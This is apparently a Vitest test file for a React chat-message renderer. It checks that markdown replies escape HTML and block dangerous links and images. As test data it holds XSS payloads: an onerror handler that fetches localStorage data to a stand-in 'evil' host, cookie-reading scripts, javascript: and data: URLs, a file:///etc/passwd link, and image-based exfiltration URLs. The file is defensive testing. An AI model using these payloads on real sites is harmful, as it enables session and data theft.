import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { MessageText } from "./message-text";

const reply = (text: string) =>
  renderToStaticMarkup(createElement(MessageText, { text, format: "reply" }));

/** Every tag name that ended up in the output. */
const tagsIn = (html: string) =>
  [...html.matchAll(/<([a-z0-9]+)/gi)].map((m) => m[1].toLowerCase());
const SAFE_TAGS = new Set([
  "div",
  "p",
  "br",
  "strong",
  "em",
  "code",
  "pre",
  "span",
  "ul",
  "ol",
  "li",
  "a",
]);

function expectOnlySafeMarkup(html: string) {
  for (const tag of tagsIn(html))
    expect(SAFE_TAGS.has(tag), `unexpected <${tag}> in ${html}`).toBe(true);
  expect(html).not.toMatch(/<img|<script|<iframe|<svg|<style|<form|<object|<embed|<link|<meta/i);
  // No attribute other than the ones we set ourselves can appear on any tag.
  for (const attrs of html.matchAll(/<[a-z0-9]+\s([^>]*)>/gi)) {
    for (const name of attrs[1].replace(/"[^"]*"/g, "").matchAll(/([a-z-]+)=/gi)) {
      expect(["class", "href", "target", "rel", "start"]).toContain(name[1]);
    }
  }
}

describe("MessageText plain", () => {
  it("shows text and keeps markup visible", () => {
    const html = renderToStaticMarkup(createElement(MessageText, { text: "<b>x</b> **y**" }));
    expect(html).toContain("&lt;b&gt;x&lt;/b&gt; **y**");
  });
});

describe("MessageText reply: HTML is text (AC-1)", () => {
  it("<script> is shown as text", () => {
    const html = reply("hi <script>alert(document.cookie)</script> there");
    expect(html).toContain("&lt;script&gt;alert(document.cookie)&lt;/script&gt;");
    expectOnlySafeMarkup(html);
  });

  it("an onerror attribute stays text, not an attribute", () => {
    const html = reply("<img src=x onerror=\"fetch('//evil/'+localStorage.key)\">");
    expect(html).toContain("&lt;img src=x onerror=");
    expectOnlySafeMarkup(html);
    expect(html).not.toMatch(/<img/);
  });

  it("onerror and handlers inside link text and alt text stay text", () => {
    const html = reply(
      '[<b onclick="x()">hi</b>](https://example.com) ![" onerror="x()](https://e.com/a.png)',
    );
    expectOnlySafeMarkup(html);
    expect(html).toContain("&lt;b onclick=");
  });

  it("unclosed and nested markup is text", () => {
    const html = reply(
      "<div><p><script>alert(1)\n\n**bold <i>x\n\n<<script>script>alert(1)<</script>/script>",
    );
    expectOnlySafeMarkup(html);
  });

  it("entities are not decoded into markup", () => {
    const html = reply("&lt;script&gt; &#60;img src=x&#62;");
    expect(html).toContain("&amp;lt;script&amp;gt;");
    expectOnlySafeMarkup(html);
  });
});

describe("MessageText reply: links (AC-3, AC-4)", () => {
  it("opens https links in a new tab with noopener noreferrer", () => {
    const html = reply("[docs](https://example.com/a?b=1)");
    expect(html).toContain(
      '<a href="https://example.com/a?b=1" target="_blank" rel="noopener noreferrer"',
    );
  });

  it("links in-app paths, with and without the locale prefix, without a new tab", () => {
    const html = reply("[plan](/en/plan) and [tasks](/tasks?x=1#top)");
    expect(html).toContain('href="/en/plan"');
    expect(html).toContain('href="/tasks?x=1#top"');
    expect(html).not.toContain("_blank");
  });

  it.each([
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "java\tscript:alert(1)",
    "java\nscript:alert(1)",
    " javascript:alert(1)",
    "\u0001javascript:alert(1)",
    "java&#115;cript:alert(1)",
    "&#106;avascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:msgbox(1)",
    "http://example.com",
    "mailto:a@b.lt",
    "tel:+37060000000",
    "file:///etc/passwd",
    "//evil.example/x",
    "/\\evil.example",
    "\\\\evil.example",
    "/api/auth/signout",
    "https://user:pw@evil.example/",
    "https://google.com@evil.example/",
    "https:///nohost",
    "evil.example/x",
    "relative/path",
    "https://example.com\u200b.evil",
    "",
  ])("never links %j", (href) => {
    const html = reply(`[click me](${href})`);
    expect(html).not.toContain("<a ");
    expect(html).not.toMatch(/href=/);
    expectOnlySafeMarkup(html);
  });

  it("a javascript: bare autolink is not a link", () => {
    expect(reply("javascript:alert(1) and <javascript:alert(1)>")).not.toContain("<a ");
  });

  it("auto-links a bare https address and keeps trailing punctuation out", () => {
    const html = reply("See https://example.com/x.");
    expect(html).toContain('href="https://example.com/x"');
    expect(html).toContain("</a>.");
  });

  it("does not nest links", () => {
    const html = reply("[a https://example.com b](https://example.org)");
    expect(html.match(/<a /g)).toHaveLength(1);
  });
});

describe("MessageText reply: images are never loaded (AC-5)", () => {
  it("a remote image becomes text, never <img>", () => {
    const html = reply("![cat](https://evil.example/p.png?d=SECRET)");
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain(">cat</a>");
    expectOnlySafeMarkup(html);
  });

  it.each([
    "![x](data:image/png;base64,AAAA)",
    "![x](http://evil.example/p.png)",
    "![x](//evil.example/p.png)",
    "![x](javascript:alert(1))",
    "![](https://evil.example/p.png)",
    '![x](https://evil.example/p.png "title")',
    "![x][ref]\n\n[ref]: https://evil.example/p.png",
    '<img src="https://evil.example/p.png">',
    '<svg onload="alert(1)"></svg>',
    '<div style="background:url(https://evil.example/p.png)">x</div>',
    "[![badge](https://evil.example/b.svg)](https://example.com)",
  ])("%j produces no image, style, or request-making element", (text) => {
    const html = reply(text);
    expectOnlySafeMarkup(html);
    expect(html).not.toMatch(/<img/i);
    // Real attributes only (visible text is escaped, so `src=` can appear as text but not in a tag).
    expect(html).not.toMatch(/<[a-z][^>]*\s(?:src|style|srcset|poster|background)=/i);
  });

  it("unsafe image address is shown as alt text only", () => {
    const html = reply("![alt text](data:image/png;base64,AAAA)");
    expect(html).toContain("alt text");
    expect(html).not.toContain("<a ");
  });
});

describe("MessageText reply: formatting (AC-2)", () => {
  it("lt sample", () => {
    expect(
      reply(
        "Štai ką **reikia** padaryti:\n\n1. Palaistyti *pomidorus*\n2. Patikrinti `lysvę 2`\n3. Žr. [gidą](/tasks)\n\n- Obuolys\n- Kriaušė",
      ),
    ).toMatchInlineSnapshot(
      `"<div class="flex min-w-0 flex-col gap-2 [overflow-wrap:anywhere]"><p>Štai ką <strong>reikia</strong> padaryti:</p><ol class="flex flex-col gap-1 pl-6 list-decimal"><li>Palaistyti <em>pomidorus</em></li><li>Patikrinti <code class="rounded bg-background/60 px-1 py-0.5 font-mono">lysvę 2</code></li><li>Žr. <a class="rounded-sm py-3.5 text-primary underline underline-offset-2 [overflow-wrap:anywhere] focus-visible:ring-2 focus-visible:ring-ring focus-visible:outline-none" href="/tasks">gidą</a></li></ol><ul class="flex flex-col gap-1 pl-6 list-disc"><li>Obuolys</li><li>Kriaušė</li></ul></div>"`,
    );
  });

  it("en sample", () => {
    expect(
      reply(
        "## Plan\nWater the **tomatoes** today.\nThen read https://example.com/guide.\n\n* one\n* two\n  more",
      ),
    ).toMatchInlineSnapshot(
      `"<div class="flex min-w-0 flex-col gap-2 [overflow-wrap:anywhere]"><p class="font-semibold">Plan</p><p>Water the <strong>tomatoes</strong> today.<br/>Then read <a href="https://example.com/guide" target="_blank" rel="noopener noreferrer" class="rounded-sm py-3.5 text-primary underline underline-offset-2 [overflow-wrap:anywhere] focus-visible:ring-2 focus-visible:ring-ring focus-visible:outline-none">https://example.com/guide</a>.</p><ul class="flex flex-col gap-1 pl-6 list-disc"><li>one</li><li>two<br/>more</li></ul></div>"`,
    );
  });

  it("wraps long words at narrow widths", () => {
    expect(reply("a".repeat(500))).toContain("[overflow-wrap:anywhere]");
    expect(reply("https://example.com/" + "a".repeat(500))).toContain(
      "text-primary underline underline-offset-2 [overflow-wrap:anywhere]",
    );
  });
});

describe("MessageText reply: code blocks and link hosts", () => {
  it("fenced code shows script and onerror as literal text", () => {
    const html = reply('```html\n<script>alert(1)</script>\n<img src=x onerror="alert(2)">\n```');
    expect(html).toContain("<pre");
    expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(html).toContain("&lt;img src=x onerror=");
    expectOnlySafeMarkup(html);
    expect(html).not.toMatch(/<script|<img/i);
  });

  it("inline code is literal text too", () => {
    const html = reply("`<img src=x onerror=alert(1)>`");
    expect(html).toContain("&lt;img src=x");
    expect(html).not.toMatch(/<img/i);
  });

  it("bidi override in a url keeps the link as text", () => {
    const html = reply("[x](https://example.com/\u202eevil)");
    expect(html).not.toContain("<a ");
    expectOnlySafeMarkup(html);
  });

  it("shows the real host when the label does not name it", () => {
    const html = reply(
      "[https-bank.example.lt](https://evil.example/login) [here](https://good.example/x)",
    );
    expect(html).toContain("(evil.example)");
    expect(html).toContain("(good.example)");
  });

  it("does not repeat the host when the label already has it", () => {
    expect(reply("[good.example docs](https://good.example/x)")).not.toMatch(/<span/);
    expect(reply("https://good.example/x")).not.toMatch(/<span/);
  });
});
